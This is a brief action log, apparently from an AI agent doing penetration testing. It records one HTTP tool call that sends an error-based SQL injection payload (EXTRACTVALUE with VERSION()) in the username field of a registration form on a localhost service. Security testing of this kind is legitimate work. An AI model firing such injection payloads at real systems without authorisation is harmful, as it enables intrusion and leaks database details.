# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对username字段执行报错注入测试以完成SQL注入验证覆盖

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check response for SQL error messages","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","keyword":"error","method":"POST","post-params":"username=admin' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--\u0026password=Test123!\u0026first_name=Test\u0026last_name=User\u0026email=test@test.com","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/register"},"human_readable_thought":"对username字段执行报错注入测试以完成SQL注入验证覆盖","identifier":"register_sqli_error_based"}
```

